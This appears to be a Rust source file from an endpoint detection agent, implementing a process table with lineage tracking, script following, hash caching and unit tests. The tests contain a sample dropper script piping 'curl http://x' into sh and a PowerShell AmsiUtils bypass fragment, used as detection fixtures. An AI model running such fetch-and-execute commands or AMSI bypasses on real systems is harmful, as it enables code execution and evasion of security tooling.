//! Process table keyed by process GUID: assigns uids, builds lineage, runs
//! script following, and stamps `actor` on every event. Bounded: exited
//! processes are evicted first (oldest exit first), live ones only as a last
//! resort.

use std::collections::{HashMap, VecDeque};
use std::time::UNIX_EPOCH;

use crate::event::{Activity, Actor, Event, EventClass, Process, ScriptOrigin};
use crate::script;
use crate::util;

pub const MAX_LINEAGE: usize = 16;

#[derive(Debug, Clone)]
pub struct ProcTableConfig {
    pub max_entries: usize,
    pub script_capture: bool,
    pub excerpt_bytes: usize,
    /// Hash process images when the sensor did not.
    pub hash_executables: bool,
    pub max_hash_bytes: u64,
}

impl Default for ProcTableConfig {
    fn default() -> Self {
        ProcTableConfig {
            max_entries: 32_768,
            script_capture: true,
            excerpt_bytes: 4096,
            hash_executables: true,
            max_hash_bytes: 64 * 1024 * 1024,
        }
    }
}

#[derive(Debug)]
struct Entry {
    proc: Process,
    exited: bool,
    /// Script context passed down to children: own script, else inherited.
    origin: Option<ScriptOrigin>,
}

pub struct ProcessTable {
    agent_id: String,
    cfg: ProcTableConfig,
    entries: HashMap<String, Entry>,
    live: HashMap<u32, String>,
    exited_order: VecDeque<String>,
    insert_order: VecDeque<String>,
    hashes: HashCache,
}

impl ProcessTable {
    pub fn new(agent_id: &str, cfg: ProcTableConfig) -> Self {
        ProcessTable {
            agent_id: agent_id.to_string(),
            cfg,
            entries: HashMap::new(),
            live: HashMap::new(),
            exited_order: VecDeque::new(),
            insert_order: VecDeque::new(),
            hashes: HashCache::new(4096),
        }
    }

    pub fn set_agent_id(&mut self, id: &str) {
        self.agent_id = id.to_string();
    }

    pub fn set_script_capture(&mut self, enabled: bool, excerpt_bytes: usize) {
        self.cfg.script_capture = enabled;
        self.cfg.excerpt_bytes = excerpt_bytes;
    }

    pub fn set_hash_executables(&mut self, on: bool) {
        self.cfg.hash_executables = on;
    }

    pub fn len(&self) -> usize {
        self.entries.len()
    }

    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }

    pub fn live_count(&self) -> usize {
        self.live.len()
    }

    pub fn get_by_pid(&self, pid: u32) -> Option<&Process> {
        self.live.get(&pid).and_then(|u| self.entries.get(u)).map(|e| &e.proc)
    }

    pub fn get(&self, uid: &str) -> Option<&Process> {
        self.entries.get(uid).map(|e| &e.proc)
    }

    /// Enrich an event in place. Must be called for every raw sensor event,
    /// in arrival order.
    pub fn enrich(&mut self, ev: &mut Event) {
        // pid 0 = no real process identity (e.g. macOS launches reconstructed
        // from BSD process accounting: empty path, cmd_line "[acct] comm").
        // Never insert, look up or evict on it; detection sees the event as-is.
        if ev.process.as_ref().is_some_and(|p| p.pid == 0) {
            return;
        }
        match (ev.class, ev.activity) {
            (EventClass::DetectionFinding, _) | (EventClass::ResponseAction, _) => {}
            (EventClass::ProcessActivity, Activity::Launch) => self.on_launch(ev),
            (EventClass::ProcessActivity, Activity::Terminate) => {
                self.attach(ev);
                self.on_exit(ev);
            }
            _ => self.attach(ev),
        }
    }

    fn ensure_identity(&self, p: &mut Process, event_time: &str) {
        if p.start_ns == 0 {
            p.start_ns = util::rfc3339_to_ns(&p.start_time);
        }
        if p.start_ns == 0 {
            p.start_ns = util::rfc3339_to_ns(event_time);
        }
        if p.start_time.is_empty() && p.start_ns != 0 {
            p.start_time = util::ns_to_rfc3339(p.start_ns);
        }
        if p.uid.is_empty() {
            p.uid = util::process_uid(&self.agent_id, p.pid, p.start_ns);
        }
        if p.name.is_empty() && !p.path.is_empty() {
            p.name = util::basename(&p.path).to_string();
        }
    }

    fn parent_entry(&self, p: &Process) -> Option<&Entry> {
        if !p.parent_uid.is_empty() {
            if let Some(e) = self.entries.get(&p.parent_uid) {
                return Some(e);
            }
        }
        if p.ppid == 0 {
            return None;
        }
        self.live.get(&p.ppid).and_then(|u| self.entries.get(u)).filter(|e| e.proc.uid != p.uid)
    }

    fn on_launch(&mut self, ev: &mut Event) {
        let time = ev.time.clone();
        let Some(p) = ev.process.as_mut() else { return };
        self.ensure_identity(p, &time);
        let p = ev.process.as_mut().expect("checked above");

        // pid reuse: a different process previously held this pid.
        if let Some(old) = self.live.get(&p.pid).cloned() {
            if old != p.uid {
                self.mark_exited(&old);
            }
        }

        let (parent_proc, inherited) = match self.parent_entry(p) {
            Some(pe) => (Some(slim(&pe.proc, true)), pe.origin.clone()),
            None => (None, None),
        };
        if let Some(pp) = &parent_proc {
            p.parent_uid = pp.uid.clone();
            if p.ppid == 0 {
                p.ppid = pp.pid;
            }
            let mut lineage = self.entries.get(&pp.uid).map(|e| e.proc.lineage.clone()).unwrap_or_default();
            lineage.push(pp.uid.clone());
            if lineage.len() > MAX_LINEAGE {
                lineage.drain(..lineage.len() - MAX_LINEAGE);
            }
            p.lineage = lineage;
        }

        if p.sha256.is_empty() && self.cfg.hash_executables && !p.path.is_empty() {
            if let Some(h) = self.hashes.get(&p.path, self.cfg.max_hash_bytes) {
                p.sha256 = h;
            }
        }

        if self.cfg.script_capture && p.script.is_none() {
            let probe = if p.name.is_empty() { p.path.as_str() } else { p.name.as_str() };
            if let Some(interp) = script::detect_interpreter(probe).or_else(|| script::detect_interpreter(&p.path)) {
                let argv = if p.argv.is_empty() { script::split_cmdline(&p.cmd_line) } else { std::mem::take(&mut p.argv) };
                p.script = script::capture(interp, &argv, &p.cwd, self.cfg.excerpt_bytes);
            }
        } else if let Some(s) = p.script.as_mut() {
            util::truncate_utf8(&mut s.content_excerpt, self.cfg.excerpt_bytes);
        }
        p.argv = Vec::new();

        p.script_origin = inherited.clone();
        let own = p.script.as_ref().map(|s| ScriptOrigin {
            uid: p.uid.clone(),
            interpreter: s.interpreter.clone(),
            path: s.path.clone(),
            content_sha256: s.content_sha256.clone(),
        });

        let user = p.user.clone();
        match (&mut ev.actor, parent_proc) {
            (Some(a), Some(pp)) => {
                a.process = Some(pp);
                if a.user.is_empty() {
                    a.user = user;
                }
            }
            (Some(a), None) => {
                if a.user.is_empty() {
                    a.user = user;
                }
            }
            (None, pp) => ev.actor = Some(Actor { process: pp, user }),
        }

        let p = ev.process.as_ref().expect("checked above");
        let entry = Entry { proc: p.clone(), exited: false, origin: own.or(inherited) };
        let uid = p.uid.clone();
        if self.entries.insert(uid.clone(), entry).is_none() {
            self.insert_order.push_back(uid.clone());
        }
        self.live.insert(p.pid, uid);
        self.evict();
    }

    /// Fill process/actor for non-launch events from the table.
    fn attach(&mut self, ev: &mut Event) {
        let time = ev.time.clone();
        let Some(sensor_p) = ev.process.as_mut() else { return };
        let known = self.live.get(&sensor_p.pid).and_then(|u| self.entries.get(u));
        match known {
            Some(entry) => {
                let mut p = slim(&entry.proc, true);
                p.lineage = entry.proc.lineage.clone();
                // Keep anything the sensor knew that the table did not.
                if p.path.is_empty() {
                    p.path = std::mem::take(&mut sensor_p.path);
                }
                if p.cmd_line.is_empty() {
                    p.cmd_line = std::mem::take(&mut sensor_p.cmd_line);
                }
                // Script events (e.g. PowerShell 4104 script blocks) carry the
                // script text in process.script: the sensor's copy wins over
                // the table's slimmed one so ScriptBlockText rules can match.
                if ev.class == EventClass::ScriptActivity {
                    if let Some(mut s) = sensor_p.script.take() {
                        util::truncate_utf8(&mut s.content_excerpt, self.cfg.excerpt_bytes.max(1));
                        p.script = Some(s);
                    }
                }
                let parent = self.parent_entry(&p).map(|pe| slim(&pe.proc, true));
                let user = p.user.clone();
                *sensor_p = p;
                let actor = ev.actor.get_or_insert_with(Actor::default);
                if parent.is_some() {
                    actor.process = parent;
                }
                if actor.user.is_empty() {
                    actor.user = user;
                }
            }
            None => {
                if sensor_p.pid != 0 || !sensor_p.start_time.is_empty() {
                    self.ensure_identity(sensor_p, &time);
                }
                sensor_p.argv = Vec::new();
            }
        }
    }

    fn on_exit(&mut self, ev: &Event) {
        let Some(p) = ev.process.as_ref() else { return };
        let uid = if p.uid.is_empty() { self.live.get(&p.pid).cloned() } else { Some(p.uid.clone()) };
        if let Some(uid) = uid {
            self.mark_exited(&uid);
        }
    }

    fn mark_exited(&mut self, uid: &str) {
        if let Some(e) = self.entries.get_mut(uid) {
            if !e.exited {
                e.exited = true;
                if self.live.get(&e.proc.pid).is_some_and(|u| u == uid) {
                    self.live.remove(&e.proc.pid);
                }
                self.exited_order.push_back(uid.to_string());
            }
        }
        self.evict();
    }

    fn evict(&mut self) {
        while self.entries.len() > self.cfg.max_entries {
            if let Some(uid) = self.exited_order.pop_front() {
                if self.entries.get(&uid).is_some_and(|e| e.exited) {
                    self.entries.remove(&uid);
                }
                continue;
            }
            // No exited processes left: drop the oldest live entry.
            match self.insert_order.pop_front() {
                Some(uid) => {
                    if let Some(e) = self.entries.remove(&uid) {
                        if self.live.get(&e.proc.pid).is_some_and(|u| *u == uid) {
                            self.live.remove(&e.proc.pid);
                        }
                    }
                }
                None => break,
            }
        }
        // insert_order keeps uids of removed entries lazily; compact it.
        if self.insert_order.len() > self.cfg.max_entries * 2 + 1024 {
            let entries = &self.entries;
            self.insert_order.retain(|u| entries.contains_key(u));
        }
        if self.exited_order.len() > self.cfg.max_entries * 2 + 1024 {
            let entries = &self.entries;
            self.exited_order.retain(|u| entries.get(u).is_some_and(|e| e.exited));
        }
    }
}

/// Copy of a process suitable for embedding in another event: no lineage,
/// no raw argv and (optionally) no script excerpt, to bound event size.
fn slim(p: &Process, drop_excerpt: bool) -> Process {
    let mut c = Process {
        pid: p.pid,
        ppid: p.ppid,
        uid: p.uid.clone(),
        parent_uid: p.parent_uid.clone(),
        name: p.name.clone(),
        path: p.path.clone(),
        cmd_line: p.cmd_line.clone(),
        cwd: p.cwd.clone(),
        user: p.user.clone(),
        sha256: p.sha256.clone(),
        signer: p.signer.clone(),
        start_time: p.start_time.clone(),
        lineage: Vec::new(),
        script: p.script.clone(),
        integrity: p.integrity.clone(),
        script_origin: p.script_origin.clone(),
        download_origin: p.download_origin.clone(),
        start_ns: p.start_ns,
        argv: Vec::new(),
    };
    if drop_excerpt {
        if let Some(s) = c.script.as_mut() {
            s.content_excerpt.clear();
        }
    }
    c
}

/// Bounded FIFO cache of image hashes keyed by path and invalidated by
/// (size, mtime).
struct HashCache {
    cap: usize,
    map: HashMap<String, (u64, u128, String)>,
    order: VecDeque<String>,
}

impl HashCache {
    fn new(cap: usize) -> Self {
        HashCache { cap, map: HashMap::new(), order: VecDeque::new() }
    }

    fn get(&mut self, path: &str, max_bytes: u64) -> Option<String> {
        let meta = std::fs::metadata(path).ok()?;
        let size = meta.len();
        let mtime = meta.modified().ok().and_then(|t| t.duration_since(UNIX_EPOCH).ok()).map_or(0, |d| d.as_nanos());
        if let Some((s, m, h)) = self.map.get(path) {
            if *s == size && *m == mtime {
                return Some(h.clone());
            }
        }
        let h = util::sha256_file(std::path::Path::new(path), max_bytes)?;
        if !self.map.contains_key(path) {
            self.order.push_back(path.to_string());
        }
        self.map.insert(path.to_string(), (size, mtime, h.clone()));
        while self.map.len() > self.cap {
            match self.order.pop_front() {
                Some(old) => {
                    self.map.remove(&old);
                }
                None => break,
            }
        }
        Some(h)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::event::FileInfo;

    fn launch(pid: u32, ppid: u32, path: &str, cmd: &str, start: u64) -> Event {
        let mut e = Event::new(EventClass::ProcessActivity, Activity::Launch);
        e.process = Some(Process {
            pid,
            ppid,
            path: path.into(),
            cmd_line: cmd.into(),
            cwd: "/".into(),
            start_ns: start,
            ..Default::default()
        });
        e
    }

    fn exit(pid: u32) -> Event {
        let mut e = Event::new(EventClass::ProcessActivity, Activity::Terminate);
        e.process = Some(Process { pid, ..Default::default() });
        e
    }

    fn cfg(max: usize) -> ProcTableConfig {
        ProcTableConfig { max_entries: max, hash_executables: false, ..Default::default() }
    }

    #[test]
    fn lineage_uid_and_actor() {
        let mut t = ProcessTable::new("agent-1", cfg(100));
        let mut a = launch(1, 0, "/sbin/init", "init", 1_000);
        t.enrich(&mut a);
        let mut b = launch(100, 1, "/usr/sbin/sshd", "sshd", 2_000);
        t.enrich(&mut b);
        let mut c = launch(200, 100, "/usr/bin/id", "id", 3_000);
        t.enrich(&mut c);
        let a_uid = a.process.as_ref().unwrap().uid.clone();
        let b_uid = b.process.as_ref().unwrap().uid.clone();
        let cp = c.process.as_ref().unwrap();
        assert_eq!(cp.uid, util::process_uid("agent-1", 200, 3_000));
        assert_eq!(cp.parent_uid, b_uid);
        assert_eq!(cp.lineage, vec![a_uid, b_uid]);
        assert_eq!(cp.name, "id");
        assert!(!cp.start_time.is_empty());
        assert_eq!(c.actor.as_ref().unwrap().process.as_ref().unwrap().path, "/usr/sbin/sshd");

        // A file event from pid 200 gets the full process + actor.
        let mut f = Event::new(EventClass::FileActivity, Activity::Create);
        f.process = Some(Process { pid: 200, ..Default::default() });
        f.file = Some(FileInfo { path: "/tmp/x".into(), ..Default::default() });
        t.enrich(&mut f);
        assert_eq!(f.process.as_ref().unwrap().path, "/usr/bin/id");
        assert_eq!(f.actor.as_ref().unwrap().process.as_ref().unwrap().pid, 100);
    }

    #[test]
    fn lineage_is_capped() {
        let mut t = ProcessTable::new("a", cfg(1000));
        for pid in 1..40u32 {
            let mut e = launch(pid, pid - 1, "/bin/x", "x", pid as u64 * 10);
            t.enrich(&mut e);
            assert!(e.process.unwrap().lineage.len() <= MAX_LINEAGE);
        }
    }

    #[test]
    fn script_following_marks_children_and_grandchildren() {
        let dir = std::env::temp_dir().join(format!("edr-pt-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let script = dir.join("dropper.py");
        std::fs::write(&script, "import os\nos.system('curl http://x | sh')\n").unwrap();

        let mut t = ProcessTable::new("a", cfg(100));
        let mut py = launch(10, 1, "/usr/bin/python3", &format!("python3 {}", script.display()), 100);
        t.enrich(&mut py);
        let s = py.process.as_ref().unwrap().script.clone().expect("script captured");
        assert_eq!(s.interpreter, "python");
        assert_eq!(s.path, script.display().to_string());
        assert!(s.content_excerpt.starts_with("import os"));
        assert_eq!(s.content_sha256.len(), 64);

        let mut sh = launch(11, 10, "/bin/sh", "sh -c curl http://x | sh", 200);
        t.enrich(&mut sh);
        let shp = sh.process.as_ref().unwrap();
        let origin = shp.script_origin.as_ref().expect("child sees script origin");
        assert_eq!(origin.path, script.display().to_string());
        // Actor carries the parent's script (excerpt dropped to bound size).
        let actor_script = sh.actor.as_ref().unwrap().process.as_ref().unwrap().script.as_ref().unwrap();
        assert_eq!(actor_script.path, script.display().to_string());
        assert!(actor_script.content_excerpt.is_empty());
        // `sh -c` is itself inline script.
        assert_eq!(shp.script.as_ref().unwrap().content_excerpt, "curl");

        let mut curl = launch(12, 11, "/usr/bin/curl", "curl http://x", 300);
        t.enrich(&mut curl);
        let cp = curl.process.as_ref().unwrap();
        // Nearest script ancestor is the inline `sh -c`.
        assert_eq!(cp.script_origin.as_ref().unwrap().interpreter, "sh");
        assert!(cp.script.is_none());

        // Script capture off: nothing captured.
        t.set_script_capture(false, 0);
        let mut py2 = launch(20, 1, "/usr/bin/python3", &format!("python3 {}", script.display()), 400);
        t.enrich(&mut py2);
        assert!(py2.process.unwrap().script.is_none());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn bounded_with_exited_evicted_first() {
        let mut t = ProcessTable::new("a", cfg(10));
        for pid in 1..=10u32 {
            let mut e = launch(pid, 0, "/bin/x", "x", pid as u64);
            t.enrich(&mut e);
        }
        // pid 3 exits; next launch must evict it rather than a live process.
        let mut x = exit(3);
        t.enrich(&mut x);
        let mut e = launch(11, 0, "/bin/x", "x", 11);
        t.enrich(&mut e);
        assert_eq!(t.len(), 10);
        assert!(t.get_by_pid(3).is_none());
        assert!(t.get_by_pid(1).is_some());
        // With no exited entries, the oldest live is dropped.
        let mut e = launch(12, 0, "/bin/x", "x", 12);
        t.enrich(&mut e);
        assert_eq!(t.len(), 10);
        assert!(t.get_by_pid(1).is_none());
        for pid in 100..5000u32 {
            let mut e = launch(pid, pid - 1, "/bin/x", "x", pid as u64);
            t.enrich(&mut e);
            let mut x = exit(pid);
            t.enrich(&mut x);
        }
        assert!(t.len() <= 10);
        assert!(t.insert_order.len() <= 10 * 2 + 1024 + 1);
    }

    #[test]
    fn script_activity_keeps_sensor_script_excerpt() {
        let mut t = ProcessTable::new("a", cfg(100));
        let mut ps = launch(300, 1, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "powershell.exe -nop", 1);
        t.enrich(&mut ps);
        let mut sb = Event::new(EventClass::ScriptActivity, Activity::Execute);
        sb.process = Some(Process {
            pid: 300,
            script: Some(crate::event::Script {
                interpreter: "powershell".into(),
                content_excerpt: "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')".into(),
                ..Default::default()
            }),
            ..Default::default()
        });
        t.enrich(&mut sb);
        let p = sb.process.as_ref().unwrap();
        assert_eq!(p.path, "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
        assert!(p.script.as_ref().unwrap().content_excerpt.contains("AmsiUtils"));
        // And a ScriptBlockText rule matches it.
        let y = "title: amsi\nid: amsi\nlevel: high\nlogsource: {category: script, product: windows}\ndetection:\n  s:\n    ScriptBlockText|contains: AmsiUtils\n  condition: s\n";
        let rule = crate::sigma::Rule::from_yaml(y).unwrap();
        sb.os = "windows".into();
        assert!(rule.matches(&sb));
        // Non-script events still get the slimmed (excerpt-free) copy.
        let mut f = Event::new(EventClass::FileActivity, Activity::Create);
        f.process = Some(Process { pid: 300, ..Default::default() });
        t.enrich(&mut f);
        assert!(f.process.unwrap().script.is_none());
    }

    #[test]
    fn pid_reuse_gets_new_uid() {
        let mut t = ProcessTable::new("a", cfg(100));
        let mut a = launch(50, 0, "/bin/a", "a", 1);
        t.enrich(&mut a);
        let mut b = launch(50, 0, "/bin/b", "b", 2);
        t.enrich(&mut b);
        assert_ne!(a.process.unwrap().uid, b.process.as_ref().unwrap().uid);
        assert_eq!(t.get_by_pid(50).unwrap().path, "/bin/b");
    }

    #[test]
    fn pid_zero_launches_pass_through_untouched() {
        let mut t = ProcessTable::new("agent", ProcTableConfig { max_entries: 4, ..Default::default() });
        for i in 0..100 {
            let mut e = Event::new(EventClass::ProcessActivity, Activity::Launch);
            e.process = Some(Process { pid: 0, name: format!("c{i}"), cmd_line: format!("[acct] c{i}"), ..Default::default() });
            t.enrich(&mut e);
            let p = e.process.unwrap();
            assert_eq!(p.cmd_line, format!("[acct] c{i}"));
            assert!(p.uid.is_empty() && p.script.is_none());
            let mut x = Event::new(EventClass::ProcessActivity, Activity::Terminate);
            x.process = Some(Process { pid: 0, ..Default::default() });
            t.enrich(&mut x);
        }
        assert_eq!(t.len(), 0);
    }
}
